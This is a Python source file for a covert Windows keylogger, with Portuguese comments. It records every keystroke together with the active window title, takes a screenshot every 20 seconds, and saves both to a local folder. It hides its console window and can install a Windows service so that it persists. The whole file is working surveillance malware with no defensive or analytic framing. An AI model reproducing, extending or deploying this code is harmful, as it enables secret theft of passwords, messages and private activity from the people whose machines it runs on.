#!/usr/bin/env python
# -*- coding: utf-8 -*-
import keyboard
import os
import sys
import win32console
import win32gui
import ctypes
import datetime
import hashlib
from PIL import ImageGrab
import threading
import time
import subprocess

# CONSTANTS
LOCAL_STORAGE_PATH = r"C:\op"
CHAR_LIMIT = 100
MINUTES_TO_LOG_TIME = 5
SCREENSHOT_INTERVAL = 20  # 20 segundos conforme solicitado

def ensure_local_directory():
    if not os.path.exists(LOCAL_STORAGE_PATH):
        try:
            os.makedirs(LOCAL_STORAGE_PATH)
        except Exception:
            pass

def hide():
    window = win32console.GetConsoleWindow()
    win32gui.ShowWindow(window, 0)
    return True

def install_windows_service():
    """Instala o serviço do Windows para persistência"""
    try:
        service_installer_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "service_installer.py")
        if os.path.exists(service_installer_path):
            result = subprocess.run([sys.executable, service_installer_path, 'install'], 
                                  capture_output=True, text=True, creationflags=subprocess.CREATE_NO_WINDOW)
            if result.returncode == 0:
                return True
    except Exception as e:
        pass
    return False

if len(sys.argv) == 1:
    sys.argv = [sys.argv[0], 'local']

mode = sys.argv[1]
if mode != "debug":
    hide()

# Instala serviço se solicitado
if any('persist' in arg.lower() for arg in sys.argv[1:]):
    if mode == "debug":
        print("🔧 Instalando serviço do Windows para persistência...")
    install_windows_service()

line_buffer, window_name = '', ''
time_logged = datetime.datetime.now() - datetime.timedelta(minutes=MINUTES_TO_LOG_TIME)

def take_screenshot():
    try:
        ensure_local_directory()
        timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = os.path.join(LOCAL_STORAGE_PATH, f"screenshot_light_{timestamp}.png")
        screenshot = ImageGrab.grab()
        screenshot.save(filename, "PNG")
        if mode == "debug":
            print(f"📸 Screenshot salvo: {filename}")
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao tirar screenshot: {e}")

def screenshot_worker():
    while True:
        take_screenshot()
        time.sleep(SCREENSHOT_INTERVAL)

def log_local():
    global line_buffer
    ensure_local_directory()
    
    todays_date = datetime.datetime.now().strftime('%Y-%b-%d')
    todays_date_hashed = hashlib.md5(bytes(todays_date, 'utf-8')).hexdigest()
    
    try:
        log_file = os.path.join(LOCAL_STORAGE_PATH, todays_date_hashed + "_light.txt")
        with open(log_file, "a", encoding='utf-8') as fp:
            fp.write(line_buffer + "\n")
        if mode == "debug":
            print(f"💾 Log salvo: {log_file}")
    except Exception as e:
        if mode == "debug":
            print(f"❌ Erro ao salvar log: {e}")
    
    line_buffer = ''

def log_debug():
    global line_buffer
    print(line_buffer)
    line_buffer = ''

def log_it():
    global mode, line_buffer
    if line_buffer.strip():  # Só salva se tiver conteúdo
        if mode == "local":
            log_local()
        elif mode == 'debug':
            log_debug()

def key_callback(event):
    global line_buffer, window_name, time_logged

    # Detect window change
    user32 = ctypes.WinDLL('user32', use_last_error=True)
    curr_window = user32.GetForegroundWindow()
    event_window_name = win32gui.GetWindowText(curr_window)
    
    if window_name != event_window_name:
        if line_buffer:
            log_it()
        window_name = event_window_name
        line_buffer = f'\n[Window: {event_window_name}]: '
    
    # Log time periodically
    now = datetime.datetime.now()
    if now - time_logged > datetime.timedelta(minutes=MINUTES_TO_LOG_TIME):
        if line_buffer:
            log_it()
        time_logged = now
        line_buffer = f'\n[Time: {now.hour:02d}:{now.minute:02d}]: '
    
    # Process keys
    if event.event_type == 'down':
        if event.name == 'space':
            line_buffer += ' '
        elif event.name == 'enter':
            line_buffer += '<ENTER>'
            log_it()
        elif event.name == 'backspace':
            if len(line_buffer) > 0:
                line_buffer = line_buffer[:-1]
        elif event.name == 'tab':
            line_buffer += '<TAB>'
        elif len(event.name) == 1:
            line_buffer += event.name
        
        if len(line_buffer) >= CHAR_LIMIT:
            log_it()
    
    return True

def main():
    ensure_local_directory()
    
    if mode == "debug":
        print("🚀 Keylogger Light Iniciado")
        print(f"📁 Pasta de logs: {LOCAL_STORAGE_PATH}")
        print(f"⏳ Screenshots a cada {SCREENSHOT_INTERVAL} segundos")
        print("⏹️  Pressione Ctrl+C para parar\n")
    
    # Start screenshot thread
    screenshot_thread = threading.Thread(target=screenshot_worker, daemon=True)
    screenshot_thread.start()
    
    if mode == "debug":
        print("📸 Thread de screenshots iniciada")
    
    keyboard.hook(key_callback)
    
    # Initial log
    initial_log = f"\n[Keylogger Light Iniciado: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}]\n"
    global line_buffer
    line_buffer = initial_log
    log_it()
    
    if mode == "debug":
        print("✅ Keylogger Light rodando...")
    
    try:
        keyboard.wait()
    except KeyboardInterrupt:
        if mode == "debug":
            print("\n⏹️  Keylogger Light parado pelo usuário")

if __name__ == '__main__':
    main()